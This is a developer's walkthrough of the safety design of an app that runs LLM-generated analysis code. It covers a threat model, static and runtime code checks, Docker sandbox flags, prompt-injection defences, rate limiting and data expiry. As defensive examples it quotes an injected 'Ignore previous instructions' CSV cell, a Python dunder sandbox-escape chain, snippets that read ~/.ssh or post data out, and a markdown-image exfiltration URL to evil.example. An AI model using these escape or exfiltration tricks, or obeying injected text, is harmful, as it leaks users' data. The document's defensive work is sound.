# Phase 3 walkthrough: safety

Same style as the Phase 1 and 2 walkthroughs: **what** each part does, **why**,
and **questions an interviewer might ask**. Security work starts with a
threat model, so this document does too.

---

## Threat model

An app that runs LLM-written code on user-uploaded data has four realistic threats:

| # | Threat | Example | Main defences |
|---|---|---|---|
| T1 | **Harmful generated code** (model mistake or manipulation) | `import os; os.system(...)`, reading `~/.ssh`, `requests.post(data)` | code policy → restricted builtins → Docker sandbox |
| T2 | **Prompt injection via data** | a CSV cell: "Ignore previous instructions and …" | untrusted-data wrapping, upload scan, image stripping; T1 defences limit damage |
| T3 | **Abuse / resource exhaustion** | a script calling `/ask` in a loop (LLM bill), infinite loops, huge allocations | rate limits, concurrency cap, timeouts, memory/CPU/pids limits, step/attempt budget |
| T4 | **Data retention** | uploaded personal or confidential data kept forever | automatic expiry, "Delete my data" |

**Out of scope (for now):** authentication and multi-user isolation (anyone
who knows a dataset id can use it; ids are random 128-bit values), TLS
(handled by the hosting platform in Phase 5), and protection against a
malicious *operator* of the server.

**Principle: defence in depth.** No single layer is trusted to be perfect.
Static checks can be bypassed, prompts can be ignored, and a container is only
as good as its flags. Each layer catches some of what the others miss, and
the Docker sandbox ensures that even total failure of the others has a small
blast radius.

```
LLM reply
  → code policy (AST)          rejects: imports outside allowlist, file/net/process I/O, eval/exec, __dunder__
  → harness runtime            restricted builtins + import allowlist + safe getattr
  → Docker container           no network · read-only fs · nobody user · no capabilities · mem/CPU/pids caps
  → result                     summary images stripped before display
```

---

## `app/security/code_policy.py`: static checks before running

**What:** Parses the generated code with Python's `ast` module (parsing never
executes anything) and walks every node. It rejects:
- imports outside a small **allowlist** (pandas, numpy, plotly, math, statistics,
  datetime, re, collections, …);
- `eval`, `exec`, `compile`, `open`, `__import__`, `globals`, `setattr`, …;
- any `__dunder__` name or attribute (the classic escape route:
  `().__class__.__bases__[0].__subclasses__()`);
- file I/O methods by name (`read_*`, `to_csv`, `to_pickle`, `np.load`,
  `fig.write_html`, …);
- `getattr` with a non-literal or private name;
- `df.query()` / `df.eval()` unless the expression is a plain string literal
  without `@` or `__` (pandas evaluates those strings, and `@` pulls in Python objects).

A rejected attempt becomes `ExecutionResult(blocked=True)` with a
`SafetyPolicyError` message listing every violation by line. The agent treats
it like any other error, so the model gets the message and rewrites the code.
The CODE prompt states the rules up front so this rarely costs a retry.

**Why an allowlist, not a blocklist?** Analysis code needs very little.
Listing what's allowed is short and safe by default; listing everything
dangerous in Python is impossible.

**Interview Qs:**
- *Can this be bypassed?* → Yes, in principle. Python is too dynamic for
  static analysis to be complete (e.g. building attribute names at runtime).
  That's why there are two more layers. Its job is to stop the obvious cases
  cheaply and give the model a clear error.
- *Why `fig.show()` allowed?* → Models write it out of habit; blocking it would
  waste retries. The harness makes it a no-op instead.

---

## Harness runtime restrictions (`app/executor/harness.py`)

**What:** The code is `exec`'d with a custom `__builtins__`: only safe
functions, an `__import__` that refuses dangerous modules (`os`, `subprocess`,
`socket`, `pickle`, `ctypes`, …), and `getattr`/`hasattr` that refuse names
starting with `_`. Library code keeps the normal builtins.

**Why a denylist here when the static check uses an allowlist?** Python looks
up `__import__` from the builtins of the code currently running, and that
includes imports a C library does lazily *while* the generated code is on the
stack. The first version used an allowlist here too, and the Phase 4
benchmark found that `Timestamp.strftime()` failed with "import of 'time' is
not allowed". So the static layer stays strict about what the model *writes*,
and the runtime layer only blocks capabilities (files, network, processes,
interpreter internals). Regression tests cover both.

**Why:** It catches what slips past the static checks, e.g. a dunder name built
at runtime (`getattr(df, "_" + "_class__")`). Tests disable the static layer
on purpose to prove the runtime layer stops these alone.

---

## `app/executor/runners.py` + `docker/sandbox.Dockerfile`: the container

**What:** `CodeExecutor` now delegates "where does the harness run" to a
**runner** (strategy pattern). `DockerRunner` builds this command, where every
flag is a control:

| Flag | Stops |
|---|---|
| `--network none` | data exfiltration, downloading payloads, attacking other hosts |
| `--read-only` + `--tmpfs /tmp:size=64m` | writing anywhere except a small RAM scratch area |
| data, harness, saved results mounted `:ro` | modifying the dataset or the harness |
| `--user 65534:65534` (nobody) | root inside the container |
| `--cap-drop ALL`, `--security-opt no-new-privileges` | privileged kernel operations, setuid escalation |
| `--memory` = `--memory-swap` | memory exhaustion (and no swap thrashing) |
| `--cpus 1`, `--pids-limit 64` | CPU hogging, fork bombs |
| `docker kill` on timeout | orphaned containers burning CPU (killing the CLI doesn't stop them) |

Only this run's temp folder is mounted read-write, so the code can't see
other users' uploads, the server's code, or `.env`.

**`EXEC_BACKEND=auto`** uses Docker when the image is built, otherwise the
subprocess runner with a **loud warning** in the logs, in `/health`
(`"sandbox": "subprocess"`) and in the UI. `EXEC_BACKEND=docker` refuses to
start without Docker, which is what production should use.

**Design details:**
- The harness is mounted, not baked into the image: changing `harness.py`
  needs no rebuild.
- Library versions are pinned in `docker/requirements-sandbox.txt` to match
  the server's, so both backends behave the same.
- Cost: ~0.9 s per run vs ~0.4 s for a subprocess (container start-up).
- The container's memory limit is the harness's own cap + 256 MB, so big
  allocations raise a clean `MemoryError` rather than an OOM kill.
- In Docker, the CPU-time rlimit usually fires before the wall-clock timeout
  (which allows 5 s for start-up), so a kill signal after the time budget is
  reported as a timeout.

**Interview Qs:**
- *Is Docker a perfect sandbox?* → No. Containers share the host kernel, so a
  kernel exploit could escape. For hostile multi-tenant workloads you'd use
  gVisor (`--runtime=runsc`), Firecracker microVMs, or a hosted sandbox like
  E2B. The runner abstraction makes adding one a new class, not a rewrite.
- *Why not E2B now?* → It needs an account and network access, and costs
  money. Docker runs locally and in CI, and teaches the underlying controls.

---

## `app/security/injection.py`: prompt-injection defences

**What:**
1. **Wrap untrusted text.** Everything derived from the data goes into prompts
   inside `<untrusted_data>` tags: the dataset description (even column names
   and filename), saved-result previews, conversation history, step results
   for the summary, and runtime tracebacks (a `KeyError` can echo a cell value).
   Every system prompt includes a rule that this text is data, never instructions.
2. **Neutralise tag spoofing.** A cell containing `</untrusted_data>` would
   otherwise "close" the wrapper; `sanitize_untrusted()` replaces such tags and
   strips control characters.
3. **Scan uploads.** Column names and *every* value of every text column are
   checked with one regex (shared between Python and DuckDB's RE2 engine), not
   just the 5 preview rows. Matches produce `DatasetInfo.warnings`, shown in
   the UI and added to the prompt.
4. **Strip images from summaries.** If injection ever succeeds, a classic
   exfiltration trick is `![](https://evil.example/?d=<secret>)`: the browser
   fetches the URL as soon as the image renders. Links stay (they need a click).

**Our own messages are not wrapped.** The safety-policy rejection contains real
instructions for the model ("only compute with df…"), so wrapping it as
untrusted would tell the model to ignore it.

**Interview Qs:**
- *Does this solve prompt injection?* → No; nobody has a complete solution.
  The tags and rules make the model much less likely to follow injected text,
  and detection informs the user. The important part is that the rest of the
  system assumes injection *can* succeed: the code still faces the policy and
  the sandbox (no network, no files), and the output is sanitised. That's
  limiting the blast radius.
- *Why not block flagged uploads?* → False positives (a support-ticket
  dataset can legitimately contain "ignore previous instructions"). Warning +
  treating it as data is the better trade-off.

---

## `app/security/rate_limit.py`: abuse limits

**What:** A **sliding-window** limiter per client IP, applied as a FastAPI
dependency: `/ask` + `/ask/single` share 10/minute, uploads 20/hour. Over the
limit → HTTP 429 with `Retry-After`. Separately, `CodeExecutor` has a
server-wide semaphore (`EXEC_MAX_CONCURRENT=4`) so bursts can't start
unlimited processes or containers.

**Why sliding window?** A fixed per-minute counter allows 2× the limit in a
burst across a minute boundary; the sliding log doesn't.

**`X-Forwarded-For` is only trusted when `TRUST_PROXY_HEADERS=true`**, i.e.
behind a reverse proxy you control. Otherwise a client could send a fake
header with every request to get a fresh budget (there's a test for this).

**Limitations:** in-memory and per-process. Multiple server instances need a
shared store (Redis); the `check()` interface stays the same.

---

## `app/data/cleanup.py`: data retention

**What:** `purge_expired()` deletes datasets older than `UPLOAD_TTL_HOURS`
(default 24) together with their saved results (same folder) and
conversations. `CleanupWorker` runs it every `CLEANUP_INTERVAL_MINUTES` on a
daemon thread started and stopped by the FastAPI **lifespan**. `DELETE
/datasets/{id}` and the UI's "Delete my data" button delete immediately.

**Why from upload time, not last use?** It gives users a simple promise:
"deleted 24 hours after upload". Uploads from before this phase have no
`created_at`, so their folder's modification time is used.

**Bug found by the UI test:** after "Delete my data", Streamlit's file uploader
still held the file and re-uploaded it on the next rerun. Fixed by changing the
uploader's widget key on delete, which resets it.

---

## Tests

| File | Covers |
|---|---|
| `test_code_policy.py` | allowed analysis code; 21 blocked patterns; line-numbered messages; runtime layer alone stops imports/open/eval/dunder getattr; `fig.show()` no-op |
| `test_docker_sandbox.py` | non-root, no network, read-only fs (writable `/tmp` only), read-only data, no secrets, memory limit, timeout kills container, artifacts, every security flag present, backend selection |
| `test_injection.py` | detection (and no false positives on normal text), tag spoofing, control chars, rule in every system prompt, upload scan beyond the preview, wrapping, policy messages unwrapped, image stripping, end-to-end summary |
| `test_rate_limit.py` | limit + Retry-After, sliding window, per-client keys, 429 via API, shared ask budget, forged vs trusted X-Forwarded-For, disable switch, concurrency cap |
| `test_cleanup.py` | expiry by age, conversations removed, TTL 0, legacy uploads, delete endpoint, worker loop/stop/failure recovery, lifespan wiring |

Docker tests skip automatically if the sandbox image isn't built.
